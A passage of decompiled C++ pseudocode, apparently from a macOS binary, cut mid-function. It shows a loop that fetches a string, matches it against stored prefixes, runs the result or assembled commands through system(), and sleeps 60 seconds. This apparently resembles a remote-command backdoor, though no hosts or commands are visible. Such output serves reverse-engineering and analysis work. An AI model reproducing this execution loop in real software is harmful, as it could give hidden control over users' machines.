                          v147->__r_.__value_.__r.__words[0] = 0;
                          if ( SHIBYTE(__str.__r_.__value_.__r.__words[2]) < 0 )
                            operator delete(__str.__r_.__value_.__l.__data_);
                          sub_100001130(&__str, &v359);
                          if ( (__str.__r_.__value_.__r.__words[2] & 0x8000000000000000LL) == 0LL )
                            size = HIBYTE(__str.__r_.__value_.__r.__words[2]);
                          else
                            size = __str.__r_.__value_.__l.__size_;
                          if ( size )
                          {
                            sub_100000EDC(&v268, &__str);
                            v136 = std::string::operator=(&i, &__str);
                          }
                          else
                          {
                            v136 = (std::string *)sleep(0x3Cu);
                          }
                          if ( SHIBYTE(__str.__r_.__value_.__r.__words[2]) < 0 )
                          {
                            operator delete(__str.__r_.__value_.__l.__data_);
                            if ( (SHIBYTE(v359.st_gid) & 0x80000000) == 0 )
                              goto LABEL_165;
LABEL_199:
                            operator delete(*(void **)&v359.st_dev);
                            if ( size )
                              goto LABEL_222;
                          }
                          else
                          {
                            if ( SHIBYTE(v359.st_gid) < 0 )
                              goto LABEL_199;
LABEL_165:
                            if ( size )
                              goto LABEL_222;
                          }
                        }
                        if ( (v141 | 7) == 0x17 )
                          v142 = 25;
                        else
                          v142 = (v141 | 7) + 1;
                        p_str = (char *)operator new(v142);
                        __str.__r_.__value_.__l.__size_ = v140 + v138;
                        __str.__r_.__value_.__r.__words[2] = v142 | 0x8000000000000000LL;
                        __str.__r_.__value_.__r.__words[0] = (std::string::size_type)p_str;
                        if ( !v138 )
                          goto LABEL_184;
LABEL_180:
                        if ( v137 >= 0 )
                          v144 = v318;
                        else
                          v144 = (void **)v318[0];
                        memmove(p_str, v144, v138);
                        goto LABEL_184;
                      }
                      v136 = (std::string *)sub_100000DEC(&v359, &v268);
                      if ( SHIBYTE(i.__r_.__value_.__r.__words[2]) < 0 )
                        operator delete(i.__r_.__value_.__l.__data_);
                      for ( i = *(std::string *)&v359.st_dev;
                            ;
                            *(_BYTE *)(i.__r_.__value_.__r.__words[0] + i.__r_.__value_.__l.__size_) = 0 )
                      {
                        while ( (SHIBYTE(i.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                        {
                          v150 = HIBYTE(i.__r_.__value_.__r.__words[2]);
                          if ( !*((_BYTE *)&i.__r_.__value_.__s + 23) )
                            goto LABEL_221;
                          v151 = *((unsigned __int8 *)&__str.__r_.__value_.__r.__words[2]
                                 + HIBYTE(i.__r_.__value_.__r.__words[2])
                                 + 7);
                          if ( v151 != 10 && v151 != 13 )
                            goto LABEL_221;
                          --*((_BYTE *)&i.__r_.__value_.__s + 23);
                          i.__r_.__value_.__s.__data_[v150 - 1] = 0;
                        }
                        if ( !i.__r_.__value_.__l.__size_ )
                          break;
                        v153 = *(unsigned __int8 *)(i.__r_.__value_.__r.__words[0] + i.__r_.__value_.__l.__size_ - 1);
                        if ( v153 != 10 && v153 != 13 )
                          break;
                        --i.__r_.__value_.__l.__size_;
                      }
                      v150 = i.__r_.__value_.__l.__size_;
LABEL_221:
                      if ( v150 )
                      {
LABEL_222:
                        sub_100001280(v136);
                        if ( v313 >= 0 )
                          v155 = v313;
                        else
                          v155 = v312;
                        if ( (i.__r_.__value_.__r.__words[2] & 0x8000000000000000LL) == 0LL )
                          v156 = SHIBYTE(i.__r_.__value_.__r.__words[2]);
                        else
                          v156 = i.__r_.__value_.__l.__size_;
                        v157 = v156 + v155;
                        if ( v156 + v155 > 0x7FFFFFFFFFFFFFF7LL )
LABEL_474:
                          sub_1000049BC(&__str);
                        v158 = (unsigned __int64)v313 >> 63;
                        v159 = (unsigned __int64)SHIBYTE(i.__r_.__value_.__r.__words[2]) >> 63;
                        while ( v157 > 0x16 )
                        {
                          if ( (v157 | 7) == 0x17 )
                            v160 = 25;
                          else
                            v160 = (v157 | 7) + 1;
                          v161 = (char *)operator new(v160);
                          __str.__r_.__value_.__l.__size_ = v157;
                          __str.__r_.__value_.__r.__words[2] = v160 | 0x8000000000000000LL;
                          __str.__r_.__value_.__r.__words[0] = (std::string::size_type)v161;
                          if ( v155 )
                            goto LABEL_237;
LABEL_241:
                          v163 = &v161[v155];
                          if ( v156 )
                          {
                            if ( (v159 & 1) != 0 )
                              p_i = (std::string *)i.__r_.__value_.__r.__words[0];
                            else
                              p_i = &i;
                            memmove(v163, p_i, v156);
                          }
                          v163[v156] = 0;
                          v165 = std::string::append(&__str, "'");
                          v166 = *(_OWORD *)&v165->__r_.__value_.__l.__data_;
                          *(_QWORD *)&v359.st_uid = *((_QWORD *)&v165->__r_.__value_.__l + 2);
                          *(_OWORD *)&v359.st_dev = v166;
                          v165->__r_.__value_.__l.__size_ = 0;
                          v165->__r_.__value_.__r.__words[2] = 0;
                          v165->__r_.__value_.__r.__words[0] = 0;
                          if ( SHIBYTE(__str.__r_.__value_.__r.__words[2]) < 0 )
                            operator delete(__str.__r_.__value_.__l.__data_);
                          sub_100001130(&__str, &v359);
                          v167 = HIBYTE(__str.__r_.__value_.__r.__words[2]);
                          v168 = __str.__r_.__value_.__l.__size_;
                          if ( (__str.__r_.__value_.__r.__words[2] & 0x8000000000000000LL) == 0LL )
                            v169 = HIBYTE(__str.__r_.__value_.__r.__words[2]);
                          else
                            v169 = __str.__r_.__value_.__l.__size_;
                          if ( !v169 )
                            goto LABEL_292;
                          v170 = v286;
                          if ( (v286 & 0x80u) != 0 )
                            v170 = (unsigned __int64)v285[1];
                          v171 = (std::string *)__str.__r_.__value_.__r.__words[0];
                          if ( v169 == v170 )
                          {
                            v172 = (__str.__r_.__value_.__r.__words[2] & 0x8000000000000000LL) == 0LL
                                 ? &__str
                                 : (std::string *)__str.__r_.__value_.__r.__words[0];
                            v173 = (v286 & 0x80u) == 0 ? v285 : (void **)v285[0];
                            if ( !memcmp(v172, v173, v169) )
                            {
LABEL_292:
                              sleep(0x3Cu);
                              goto LABEL_457;
                            }
                          }
                          v174 = v305;
                          if ( (v305 & 0x80u) != 0 )
                            v174 = (unsigned __int64)v304[1];
                          if ( (v167 & 0x80u) == 0LL )
                            v175 = &__str;
                          else
                            v175 = v171;
                          if ( v169 == v174 )
                          {
                            v176 = (v305 & 0x80u) == 0 ? v304 : (void **)v304[0];
                            if ( !memcmp(v175, v176, v169) )
                            {
                              v208 = (char)v279;
                              if ( (v279 & 0x80u) == 0 )
                                v209 = v279;
                              else
                                v209 = v278;
                              v210 = SHIBYTE(v270);
                              if ( v270 >= 0 )
                                v211 = HIBYTE(v270);
                              else
                                v211 = v269;
                              v212 = v211 + v209;
                              if ( v211 + v209 > 0x7FFFFFFFFFFFFFF7LL )
                                sub_1000049BC(&v257);
                              if ( v212 <= 0x16 )
                              {
                                v258 = 0;
                                v259 = 0;
                                v257 = nullptr;
                                v214 = (char *)&v257;
                                HIBYTE(v259) = v211 + v209;
                                if ( !v209 )
                                  goto LABEL_373;
                              }
                              else
                              {
                                if ( (v212 | 7) == 0x17 )
                                  v213 = 25;
                                else
                                  v213 = (v212 | 7) + 1;
                                v214 = (char *)operator new(v213);
                                v258 = v211 + v209;
                                v259 = v213 | 0x8000000000000000LL;
                                v257 = v214;
                                if ( !v209 )
                                {
LABEL_373:
                                  v223 = &v214[v209];
                                  if ( v211 )
                                  {
                                    if ( v210 >= 0 )
                                      v224 = &v268;
                                    else
                                      v224 = v268;
                                    memmove(v223, v224, v211);
                                  }
                                  v223[v211] = 0;
                                  if ( v259 >= 0 )
                                    v225 = (const char *)&v257;
                                  else
                                    v225 = (const char *)v257;
                                  system(v225);
                                  if ( SHIBYTE(v259) < 0 )
                                    operator delete(v257);
                                  v226 = (char)v279;
                                  if ( (v279 & 0x80u) == 0 )
                                    v227 = v279;
                                  else
                                    v227 = v278;
                                  v228 = SHIBYTE(v273);
                                  if ( v273 >= 0 )
                                    v229 = HIBYTE(v273);
                                  else
                                    v229 = v272;
                                  v230 = v229 + v227;
                                  if ( v229 + v227 > 0x7FFFFFFFFFFFFFF7LL )
                                    sub_1000049BC(&v257);
                                  if ( v230 <= 0x16 )
                                  {
                                    v258 = 0;
                                    v259 = 0;
                                    v257 = nullptr;
                                    v232 = (char *)&v257;
                                    HIBYTE(v259) = v229 + v227;
                                    if ( !v227 )
                                      goto LABEL_401;
                                  }
                                  else
                                  {
                                    if ( (v230 | 7) == 0x17 )
                                      v231 = 25;
                                    else
                                      v231 = (v230 | 7) + 1;
                                    v232 = (char *)operator new(v231);
                                    v258 = v229 + v227;
                                    v259 = v231 | 0x8000000000000000LL;
                                    v257 = v232;
                                    if ( !v227 )
                                    {
LABEL_401:
                                      v234 = &v232[v227];
                                      if ( v229 )
                                      {
                                        if ( v228 >= 0 )
                                          v235 = &v271;
                                        else
                                          v235 = v271;
                                        memmove(v234, v235, v229);
                                      }
                                      v234[v229] = 0;
                                      if ( v259 >= 0 )
                                        v236 = (const char *)&v257;
                                      else
                                        v236 = (const char *)v257;
                                      system(v236);
                                      if ( SHIBYTE(v259) < 0 )
                                        operator delete(v257);
                                      v237 = (char)v279;
                                      if ( (v279 & 0x80u) == 0 )
                                        v238 = v279;
                                      else
                                        v238 = v278;
                                      v239 = SHIBYTE(v267);
                                      if ( v267 >= 0 )
                                        v240 = HIBYTE(v267);
                                      else
                                        v240 = v266;
                                      v241 = v240 + v238;
                                      if ( v240 + v238 > 0x7FFFFFFFFFFFFFF7LL )
                                        sub_1000049BC(&v257);
                                      if ( v241 <= 0x16 )
                                      {
                                        v258 = 0;
                                        v259 = 0;
                                        v257 = nullptr;
                                        v243 = (char *)&v257;
                                        HIBYTE(v259) = v240 + v238;
                                        if ( !v238 )
                                          goto LABEL_429;
                                      }
                                      else
                                      {
                                        if ( (v241 | 7) == 0x17 )
                                          v242 = 25;
                                        else
                                          v242 = (v241 | 7) + 1;
                                        v243 = (char *)operator new(v242);
                                        v258 = v240 + v238;
                                        v259 = v242 | 0x8000000000000000LL;
                                        v257 = v243;
                                        if ( !v238 )
                                        {
LABEL_429:
                                          v245 = &v243[v238];
                                          if ( v240 )
                                          {
                                            if ( v239 >= 0 )
                                              v246 = &v265;
                                            else
                                              v246 = v265;
                                            memmove(v245, v246, v240);
                                          }
                                          v245[v240] = 0;
                                          if ( v259 >= 0 )
                                            v247 = (const char *)&v257;
                                          else
                                            v247 = (const char *)v257;
                                          system(v247);
                                          if ( SHIBYTE(v259) < 0 )
                                          {
                                            operator delete(v257);
                                            v254 = 0;
                                            v216 = 1;
                                            if ( (SHIBYTE(__str.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                                            {
LABEL_458:
                                              if ( (SHIBYTE(v359.st_gid) & 0x80000000) == 0 )
                                                goto LABEL_459;
                                              goto LABEL_466;
                                            }
                                          }
                                          else
                                          {
                                            v254 = 0;
                                            v216 = 1;
                                            if ( (SHIBYTE(__str.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                                              goto LABEL_458;
                                          }
                                          goto LABEL_465;
                                        }
                                      }
                                      if ( v237 >= 0 )
                                        v244 = &v277;
                                      else
                                        v244 = v277;
                                      memmove(v243, v244, v238);
                                      goto LABEL_429;
                                    }
                                  }
                                  if ( v226 >= 0 )
                                    v233 = &v277;
                                  else
                                    v233 = v277;
                                  memmove(v232, v233, v227);
                                  goto LABEL_401;
                                }
                              }
                              if ( v208 >= 0 )
                                v222 = &v277;
                              else
                                v222 = v277;
                              memmove(v214, v222, v209);
                              goto LABEL_373;
                            }
                          }
                          v177 = (void **)v298[0];
                          if ( (v299 & 0x80u) != 0 )
                          {
                            v178 = (unsigned __int64)v298[1];
                          }
                          else
                          {
                            v177 = v298;
                            v178 = v299;
                          }
                          if ( v169 >= v178 )
                            v179 = v178;
                          else
                            v179 = v169;
                          v180 = (unsigned __int8 *)v175 + v179;
                          if ( v178 )
                          {
                            v183 = *(unsigned __int8 *)v177;
                            v181 = (unsigned __int8 *)v177 + 1;
                            v182 = v183;
                            v184 = v175;
                            v185 = (std::string *)v180;
LABEL_280:
                            while ( 2 )
                            {
                              v186 = (unsigned __int8 *)&v184->__r_.__value_.__s.__data_[1];
                              while ( (unsigned __int8)v184->__r_.__value_.__s.__data_[0] != v182 )
                              {
                                v184 = (std::string *)((char *)v184 + 1);
                                ++v186;
                                if ( v184 == (std::string *)v180 )
                                  goto LABEL_294;
                              }
                              v187 = (char *)(v178 - 1);
                              v188 = v181;
                              while ( v187 )
                              {
                                if ( v186 == v180 )
                                  goto LABEL_294;
                                v190 = *v186++;
                                v189 = v190;
                                v191 = *v188++;
                                --v187;
                                if ( v189 != v191 )
                                {
                                  v184 = (std::string *)((char *)v184 + 1);
                                  if ( v184 != (std::string *)v180 )
                                    goto LABEL_280;
                                  goto LABEL_294;
                                }
                              }
                              v185 = v184;
                              v184 = (std::string *)((char *)v184 + 1);
                              if ( v184 != (std::string *)v180 )
                                continue;
                              break;
                            }
                          }
                          else
                          {
                            v185 = (std::string *)v180;
                          }
LABEL_294:
                          v192 = v185 != (std::string *)v180 || v178 == 0;
                          if ( v192 && v185 == v175 )
                          {
                            if ( (v167 & 0x80) != 0 )
                            {
                              if ( v168 < v178 )
LABEL_526:
                                sub_10000550C(&v257);
                            }
                            else
                            {
                              if ( v178 > v167 )
                                goto LABEL_526;
                              v171 = &__str;
                              v168 = v167;
                            }
                            v217 = v168 - v178;
                            if ( v168 - v178 > 0x7FFFFFFFFFFFFFF7LL )
                              sub_1000049BC(&v257);
                            if ( v217 >= 0x17 )
                            {
                              if ( (v217 | 7) == 0x17 )
                                v219 = 25;
                              else
                                v219 = (v217 | 7) + 1;
                              v218 = operator new(v219);
                              v258 = v168 - v178;
                              v259 = v219 | 0x8000000000000000LL;
                              v257 = v218;
                            }
                            else
                            {
                              HIBYTE(v259) = v168 - v178;
                              v218 = &v257;
                              if ( v168 == v178 )
                              {
LABEL_358:
                                *((_BYTE *)v218 + v217) = 0;
                                sub_10000096C(v255, &v257);
                                if ( v256 >= 0 )
                                  v220 = v255;
                                else
                                  v220 = (void **)v255[0];
                                if ( system((const char *)v220) )
                                {
                                  v221 = std::ostream::operator<<(&std::cout);
                                  sub_100005078(v221, "\n", 1);
                                }
                                sleep(0x3Cu);
                                if ( v256 < 0 )
                                {
                                  operator delete(v255[0]);
                                  if ( SHIBYTE(v259) < 0 )
                                    goto LABEL_367;
                                }
                                else if ( SHIBYTE(v259) < 0 )
                                {
LABEL_367:
                                  operator delete(v257);
                                }
LABEL_457:
                                v216 = 8;
                                if ( (SHIBYTE(__str.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                                  goto LABEL_458;
                                goto LABEL_465;
                              }
                            }
                            memmove(v218, (char *)v171 + v178, v168 - v178);
                            goto LABEL_358;
                          }
                          v193 = v292;
                          if ( (v293 & 0x80u) == 0 )
                          {
                            v194 = v293;
                          }
                          else
                          {
                            v193 = (void **)v292[0];
                            v194 = (unsigned __int64)v292[1];
                          }
                          if ( v169 >= v194 )
                            v195 = v194;
                          else
                            v195 = v169;
                          v196 = (unsigned __int8 *)v175 + v195;
                          if ( v194 )
                          {
                            v199 = *(unsigned __int8 *)v193;
                            v197 = (unsigned __int8 *)v193 + 1;
                            v198 = v199;
                            v200 = v175;
                            v201 = (std::string *)v196;
LABEL_311:
                            while ( 2 )
                            {
                              v202 = (unsigned __int8 *)&v200->__r_.__value_.__s.__data_[1];
                              while ( (unsigned __int8)v200->__r_.__value_.__s.__data_[0] != v198 )
                              {
                                v200 = (std::string *)((char *)v200 + 1);
                                ++v202;
                                if ( v200 == (std::string *)v196 )
                                  goto LABEL_337;
                              }
                              v203 = (char *)(v194 - 1);
                              v204 = v197;
                              while ( v203 )
                              {
                                if ( v202 == v196 )
                                  goto LABEL_337;
                                v206 = *v202++;
                                v205 = v206;
                                v207 = *v204++;
                                --v203;
                                if ( v205 != v207 )
                                {
                                  v200 = (std::string *)((char *)v200 + 1);
                                  if ( v200 != (std::string *)v196 )
                                    goto LABEL_311;
                                  goto LABEL_337;
                                }
                              }
                              v201 = v200;
                              v200 = (std::string *)((char *)v200 + 1);
                              if ( v200 != (std::string *)v196 )
                                continue;
                              break;
                            }
                          }
                          else
                          {
                            v201 = (std::string *)v196;
                          }
LABEL_337:
                          v215 = v201 != (std::string *)v196 || v194 == 0;
                          if ( !v215 || v201 != v175 )
                          {
                            sleep(0x3Cu);
                            v216 = 0;
                            if ( (SHIBYTE(__str.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                              goto LABEL_458;
                            goto LABEL_465;
                          }
                          if ( (v167 & 0x80) != 0 )
                          {
                            if ( v168 < v194 )
LABEL_529:
                              sub_10000550C(&v257);
                          }
                          else
                          {
                            if ( v194 > v167 )
                              goto LABEL_529;
                            v171 = &__str;
                            v168 = v167;
                          }
                          v248 = v168 - v194;
                          if ( v168 - v194 > 0x7FFFFFFFFFFFFFF7LL )
                            sub_1000049BC(&v257);
                          if ( v248 >= 0x17 )
                          {
                            if ( (v248 | 7) == 0x17 )
                              v250 = 25;
                            else
                              v250 = (v248 | 7) + 1;
                            v249 = operator new(v250);
                            v258 = v168 - v194;
                            v259 = v250 | 0x8000000000000000LL;
                            v257 = v249;
                          }
                          else
                          {
                            HIBYTE(v259) = v168 - v194;
                            v249 = &v257;
                            if ( v168 == v194 )
                              goto LABEL_450;
                          }
                          memmove(v249, (char *)v171 + v194, v168 - v194);
LABEL_450:
                          *((_BYTE *)v249 + v248) = 0;
                          sub_10000096C(v255, &v257);
                          if ( v256 >= 0 )
                            v251 = v255;
                          else
                            v251 = (void **)v255[0];
                          if ( system((const char *)v251) )
                          {
                            v252 = std::ostream::operator<<(&std::cout);
                            sub_100005078(v252, "\n", 1);
                          }
                          sleep(0x3Cu);
                          if ( v256 < 0 )
                          {
                            operator delete(v255[0]);
                            if ( (SHIBYTE(v259) & 0x80000000) == 0 )
                              goto LABEL_457;
                          }
                          else if ( (SHIBYTE(v259) & 0x80000000) == 0 )
                          {
                            goto LABEL_457;
                          }
                          operator delete(v257);
                          v216 = 8;
                          if ( (SHIBYTE(__str.__r_.__value_.__r.__words[2]) & 0x80000000) == 0 )
                            goto LABEL_458;
LABEL_465:
                          operator delete(__str.__r_.__value_.__l.__data_);
                          if ( (SHIBYTE(v359.st_gid) & 0x80000000) == 0 )
                          {
LABEL_459:
                            if ( (v216 | 8) != 8 )
                              goto LABEL_475;
                            goto LABEL_467;
                          }
LABEL_466:
                          operator delete(*(void **)&v359.st_dev);
                          if ( (v216 | 8) != 8 )
                          {
LABEL_475:
                            v28 = v254;
                            if ( (*((_BYTE *)&i.__r_.__value_.__s + 23) & 0x80) != 0 )
                              goto LABEL_476;
                            goto LABEL_477;
                          }
LABEL_467:
                          v158 = (unsigned __int64)v313 >> 63;
                          if ( v313 >= 0 )
                            v155 = v313;
                          else
                            v155 = v312;
                          v159 = (unsigned __int64)SHIBYTE(i.__r_.__value_.__r.__words[2]) >> 63;
                          if ( (i.__r_.__value_.__r.__words[2] & 0x8000000000000000LL) == 0LL )
                            v156 = SHIBYTE(i.__r_.__value_.__r.__words[2]);
                          else
                            v156 = i.__r_.__value_.__l.__size_;
                          v157 = v156 + v155;
                          if ( v156 + v155 > 0x7FFFFFFFFFFFFFF7LL )
                            goto LABEL_474;
                        }
                        memset(&__str, 0, sizeof(__str));
                        v161 = (char *)&__str;
                        *((_BYTE *)&__str.__r_.__value_.__s + 23) = v157;
                        if ( !v155 )
                          goto LABEL_241;
LABEL_237:
                        if ( (v158 & 1) != 0 )
                          v162 = v311;
                        else
                          v162 = &v311;
                        memmove(v161, v162, v155);
                        goto LABEL_241;
                      }
                      v28 = 1;
                      if ( (*((_BYTE *)&i.__r_.__value_.__s + 23) & 0x80) != 0 )
LABEL_476:
                        operator delete(i.__r_.__value_.__l.__data_);
LABEL_477:
                      if ( SHIBYTE(v264) < 0 )
                      {
                        operator delete(v262);
                        if ( (SHIBYTE(v267) & 0x80000000) == 0 )
                        {
LABEL_479:
                          if ( (SHIBYTE(v270) & 0x80000000) == 0 )
                          {
LABEL_480:
                            if ( (SHIBYTE(v273) & 0x80000000) == 0 )
                            {
LABEL_481:
                              if ( (SHIBYTE(v276) & 0x80000000) == 0 )
                              {
LABEL_482:
                                if ( ((char)v279 & 0x80000000) == 0 )
                                {
LABEL_483:
                                  if ( (v281 & 0x80000000) == 0 )
                                  {
LABEL_484:
                                    if ( (v284 & 0x80000000) == 0 )
                                    {
LABEL_485:
                                      if ( ((char)v286 & 0x80000000) == 0 )
                                      {
LABEL_486:
                                        if ( (v288 & 0x80000000) == 0 )
                                        {
LABEL_487:
                                          if ( (v291 & 0x80000000) == 0 )
                                          {
LABEL_488:
                                            if ( ((char)v293 & 0x80000000) == 0 )
                                            {
LABEL_489:
                                              if ( (v295 & 0x80000000) == 0 )
                                              {
LABEL_490:
                                                if ( (SHIBYTE(v297) & 0x80000000) == 0 )
                                                {
LABEL_491:
                                                  if ( ((char)v299 & 0x80000000) == 0 )
                                                  {
LABEL_492:
                                                    if ( (v301 & 0x80000000) == 0 )
                                                    {
LABEL_493:
                                                      if ( (v303[7] & 0x80000000) == 0 )
                                                      {
LABEL_494:
                                                        if ( ((char)v305 & 0x80000000) == 0 )
                                                        {
LABEL_495:
                                                          if ( (v307 & 0x80000000) == 0 )
                                                          {
LABEL_496:
                                                            if ( (v310 & 0x80000000) == 0 )
                                                            {
LABEL_497:
                                                              if ( (v313 & 0x80000000) == 0 )
                                                              {
LABEL_498:
                                                                if ( (v315 & 0x80000000) == 0 )
                                                                {
LABEL_499:
                                                                  if ( (SHIBYTE(v317) & 0x80000000) == 0 )
                                                                  {
LABEL_500:
                                                                    if ( ((char)v319 & 0x80000000) == 0 )
                                                                    {
LABEL_501:
                                                                      if ( (v321 & 0x80000000) == 0 )
                                                                      {
LABEL_502:
                                                                        if ( (SHIBYTE(v323) & 0x80000000) == 0 )
                                                                        {
LABEL_503:
                                                                          if ( ((char)v325 & 0x80000000) == 0 )
                                                                          {
LABEL_504:
                                                                            if ( (v327 & 0x80000000) == 0 )
                                                                            {
LABEL_505:
                                                                              if ( (SHIBYTE(v329) & 0x80000000) == 0 )
                                                                              {
LABEL_506:
                                                                                if ( ((char)v331 & 0x80000000) == 0 )
                                                                                {
LABEL_507:
                                                                                  if ( (v333 & 0x80000000) == 0 )
                                                                                  {
LABEL_508:
                                                                                    if ( (v336 & 0x80000000) == 0 )
                                                                                    {
LABEL_509:
                                                                                      if ( ((char)v338 & 0x80000000) == 0 )
                                                                                      {
LABEL_510:
                                                                                        if ( (v340 & 0x80000000) == 0 )
                                                                                        {
LABEL_511:
                                                                                          if ( (SHIBYTE(v342)
                                                                                              & 0x80000000) == 0 )
                                                                                          {
LABEL_512:
                                                                                            if ( (v344 & 0x80000000) == 0 )
                                                                                            {
LABEL_513:
                                                                                              if ( (v346 & 0x80000000) == 0 )
                                                                                              {
LABEL_514:
                                                                                                if ( (SHIBYTE(v348) & 0x80000000) == 0 )
                                                                                                {
LABEL_515:
                                                                                                  if ( (v350 & 0x80000000) == 0 )
                                                                                                    goto LABEL_516;
LABEL_10:
                                                                                                  operator delete(__p[0]);
                                                                                                  if ( v352 < 0 )
                                                                                                    goto LABEL_11;
                                                                                                  goto LABEL_517;
                                                                                                }
LABEL_152:
                                                                                                operator delete(v347);
                                                                                                if ( (v350 & 0x80000000) == 0 )
                                                                                                  goto LABEL_516;
                                                                                                goto LABEL_10;
                                                                                              }
LABEL_151:
                                                                                              operator delete(v345[0]);
                                                                                              if ( (SHIBYTE(v348)
                                                                                                  & 0x80000000) == 0 )
                                                                                                goto LABEL_515;
                                                                                              goto LABEL_152;
                                                                                            }
LABEL_150:
                                                                                            operator delete(v343);
                                                                                            if ( (v346 & 0x80000000) == 0 )
                                                                                              goto LABEL_514;
                                                                                            goto LABEL_151;
                                                                                          }
LABEL_149:
                                                                                          operator delete(v341);
                                                                                          if ( (v344 & 0x80000000) == 0 )
                                                                                            goto LABEL_513;
                                                                                          goto LABEL_150;
                                                                                        }
LABEL_148:
                                                                                        operator delete(v339[0]);
                                                                                        if ( (SHIBYTE(v342) & 0x80000000) == 0 )
                                                                                          goto LABEL_512;
                                                                                        goto LABEL_149;
                                                                                      }
LABEL_147:
                                                                                      operator delete(v337[0]);
                                                                                      if ( (v340 & 0x80000000) == 0 )
                                                                                        goto LABEL_511;
                                                                                      goto LABEL_148;
                                                                                    }
LABEL_146:
                                                                                    operator delete(v334);
                                                                                    if ( ((char)v338 & 0x80000000) == 0 )
                                                                                      goto LABEL_510;
                                                                                    goto LABEL_147;
                                                                                  }
LABEL_145:
                                                                                  operator delete(v332[0]);
                                                                                  if ( (v336 & 0x80000000) == 0 )
                                                                                    goto LABEL_509;
                                                                                  goto LABEL_146;
                                                                                }
LABEL_144:
                                                                                operator delete(v330[0]);
                                                                                if ( (v333 & 0x80000000) == 0 )
                                                                                  goto LABEL_508;
                                                                                goto LABEL_145;
                                                                              }
LABEL_143:
                                                                              operator delete(*(void **)v328);
                                                                              if ( ((char)v331 & 0x80000000) == 0 )
                                                                                goto LABEL_507;
                                                                              goto LABEL_144;
                                                                            }
LABEL_142:
                                                                            operator delete(v326[0]);
                                                                            if ( (SHIBYTE(v329) & 0x80000000) == 0 )
                                                                              goto LABEL_506;
                                                                            goto LABEL_143;
                                                                          }
LABEL_141:
                                                                          operator delete(v324[0]);
                                                                          if ( (v327 & 0x80000000) == 0 )
                                                                            goto LABEL_505;
                                                                          goto LABEL_142;
                                                                        }
LABEL_140:
                                                                        operator delete(v322);
                                                                        if ( ((char)v325 & 0x80000000) == 0 )
                                                                          goto LABEL_504;
                                                                        goto LABEL_141;
                                                                      }
LABEL_139:
                                                                      operator delete(v320[0]);
                                                                      if ( (SHIBYTE(v323) & 0x80000000) == 0 )
                                                                        goto LABEL_503;
                                                                      goto LABEL_140;
                                                                    }
LABEL_138:
                                                                    operator delete(v318[0]);
                                                                    if ( (v321 & 0x80000000) == 0 )
                                                                      goto LABEL_502;
                                                                    goto LABEL_139;
                                                                  }
LABEL_137:
                                                                  operator delete(v316);
                                                                  if ( ((char)v319 & 0x80000000) == 0 )
                                                                    goto LABEL_501;
                                                                  goto LABEL_138;
                                                                }
LABEL_136:
                                                                operator delete(v314[0]);
                                                                if ( (SHIBYTE(v317) & 0x80000000) == 0 )
                                                                  goto LABEL_500;
                                                                goto LABEL_137;
                                                              }
LABEL_135:
                                                              operator delete(v311);
                                                              if ( (v315 & 0x80000000) == 0 )
                                                                goto LABEL_499;
                                                              goto LABEL_136;
                                                            }
LABEL_134:
                                                            operator delete((void *)v308);
                                                            if ( (v313 & 0x80000000) == 0 )
                                                              goto LABEL_498;
                                                            goto LABEL_135;
                                                          }
LABEL_133:
                                                          operator delete(v306[0]);
                                                          if ( (v310 & 0x80000000) == 0 )
                                                            goto LABEL_497;
                                                          goto LABEL_134;
                                                        }
LABEL_132:
                                                        operator delete(v304[0]);
                                                        if ( (v307 & 0x80000000) == 0 )
                                                          goto LABEL_496;
                                                        goto LABEL_133;
                                                      }
LABEL_131:
                                                      operator delete((void *)v302);
                                                      if ( ((char)v305 & 0x80000000) == 0 )
                                                        goto LABEL_495;
                                                      goto LABEL_132;
                                                    }
LABEL_130:
                                                    operator delete(v300[0]);
                                                    if ( (v303[7] & 0x80000000) == 0 )
                                                      goto LABEL_494;
                                                    goto LABEL_131;
                                                  }
LABEL_129:
                                                  operator delete(v298[0]);
                                                  if ( (v301 & 0x80000000) == 0 )
                                                    goto LABEL_493;
                                                  goto LABEL_130;
                                                }
LABEL_128:
                                                operator delete(*(void **)v296);
                                                if ( ((char)v299 & 0x80000000) == 0 )
                                                  goto LABEL_492;
                                                goto LABEL_129;
                                              }
LABEL_127:
                                              operator delete(v294[0]);
                                              if ( (SHIBYTE(v297) & 0x80000000) == 0 )
                                                goto LABEL_491;
                                              goto LABEL_128;
                                            }
LABEL_126:
                                            operator delete(v292[0]);
                                            if ( (v295 & 0x80000000) == 0 )
                                              goto LABEL_490;
                                            goto LABEL_127;
                                          }
LABEL_125:
                                          operator delete(v289);
                                          if ( ((char)v293 & 0x80000000) == 0 )
                                            goto LABEL_489;
                                          goto LABEL_126;
                                        }
LABEL_124:
                                        operator delete(v287[0]);
                                        if ( (v291 & 0x80000000) == 0 )
                                          goto LABEL_488;
                                        goto LABEL_125;
                                      }
LABEL_123:
                                      operator delete(v285[0]);
                                      if ( (v288 & 0x80000000) == 0 )
                                        goto LABEL_487;
                                      goto LABEL_124;
                                    }
LABEL_122:
                                    operator delete((void *)v282);
                                    if ( ((char)v286 & 0x80000000) == 0 )
                                      goto LABEL_486;
                                    goto LABEL_123;
                                  }
LABEL_121:
                                  operator delete(v280[0]);
                                  if ( (v284 & 0x80000000) == 0 )
                                    goto LABEL_485;
                                  goto LABEL_122;
                                }
LABEL_120:
                                operator delete(v277);
                                if ( (v281 & 0x80000000) == 0 )
                                  goto LABEL_484;
                                goto LABEL_121;
                              }
LABEL_119:
                              operator delete(__dst);
                              if ( ((char)v279 & 0x80000000) == 0 )
                                goto LABEL_483;
                              goto LABEL_120;
                            }
LABEL_118:
                            operator delete(v271);
                            if ( (SHIBYTE(v276) & 0x80000000) == 0 )
                              goto LABEL_482;
                            goto LABEL_119;
                          }
LABEL_117:
                          operator delete(v268);
                          if ( (SHIBYTE(v273) & 0x80000000) == 0 )
                            goto LABEL_481;
                          goto LABEL_118;
                        }
                      }
                      else if ( (SHIBYTE(v267) & 0x80000000) == 0 )
                      {
                        goto LABEL_479;
                      }
                    }
                    else
                    {
                      v28 = 0;
                      if ( (SHIBYTE(v267) & 0x80000000) == 0 )
                        goto LABEL_479;
                    }
                    operator delete(v265);
                    if ( (SHIBYTE(v270) & 0x80000000) == 0 )
                      goto LABEL_480;
                    goto LABEL_117;
                  }
                }
                if ( v96 >= 0 )
                  v119 = (void **)&__dst;
                else
                  v119 = __dst;
